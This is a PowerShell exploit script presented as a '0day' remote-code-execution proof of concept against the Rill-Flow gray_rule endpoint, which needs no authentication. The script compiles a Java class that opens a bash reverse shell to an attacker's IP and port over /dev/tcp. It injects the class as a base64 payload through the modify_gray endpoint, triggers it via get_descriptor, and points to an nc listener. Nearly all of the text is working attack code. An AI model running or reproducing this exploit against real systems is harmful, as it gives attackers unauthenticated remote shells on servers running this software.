# Rill-Flow RCE PoC — gray_rule endpoint
# Author: Frederick
# Target: localhost:8080, no auth required
# Usage: powershell -ExecutionPolicy Bypass -File poc.ps1 [target_ip] [target_port]

param(
    [string]$Target = "http://localhost:8080",
    [string]$AttackerIP = "",
    [int]$AttackerPort = 
)

$ErrorActionPreference = "SilentlyContinue"
$JDK = "C:\Penetration\ProgramTools\Java\jdk-21\bin"

Write-Host @"

========================================
 Rill-Flow 0day RCE — gray_rule endpoint
 Target: $Target
 Shell:  $AttackerIP`:$AttackerPort
 Author: Frederick
========================================

"@ -ForegroundColor Cyan

# Step 1: Generate evil class with random name (avoids LinkageError on replay)
Write-Host "[1/3] Compiling evil class (bash reverse shell)..." -ForegroundColor Yellow
$className = "R" + (Get-Random -Minimum 10000 -Maximum 99999)
$tmp = "$env:TEMP\rce_$(Get-Random)"
mkdir $tmp -Force | Out-Null

@"
public class $className {
    static {
        try {
            String[] cmd = {"/bin/bash", "-c", "bash -i >& /dev/tcp/$AttackerIP/$AttackerPort 0>&1"};
            Runtime.getRuntime().exec(cmd);
        } catch (Exception e) {}
    }
}
"@ | Out-File "$tmp\$className.java" -Encoding ASCII

& "$JDK\javac.exe" --release 17 "$tmp\$className.java" -d $tmp 2>$null
$classFile = Get-ChildItem "$tmp\$className.class" -ErrorAction Stop
$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($classFile.FullName))
Remove-Item -Recurse -Force $tmp
Write-Host "  [+] $className.class compiled — base64: $($b64.Length) chars" -ForegroundColor Green

# Step 2: Inject
Write-Host "[2/3] Injecting gray_rule (no auth)..." -ForegroundColor Yellow
$payload = "use org.springframework.util.*;use org.springframework.cglib.core.*;let bytes = Base64Utils.decodeFromString('$b64');ReflectUtils.defineClass('$className', bytes, ClassLoader.getSystemClassLoader())"

$body = @{add='true'; business_id='x'; feature_name='x'; alias='a'; gray_rule=$payload}
Invoke-RestMethod -Uri "$Target/flow/bg/manage/descriptor/modify_gray.json" -Method POST -Body $body | Out-Null
Write-Host "  [+] Payload stored in Redis" -ForegroundColor Green

# Step 3: Trigger
Write-Host "[3/3] Triggering execution..." -ForegroundColor Yellow
Invoke-RestMethod -Uri "$Target/flow/bg/manage/descriptor/get_descriptor.json?descriptor_id=x:x" `
    -Method POST -Body '{}' -ContentType "application/json" | Out-Null

Write-Host @"

  ========================================
   RCE FIRED — check nc -lvnp $AttackerPort
  ========================================

"@ -ForegroundColor Red
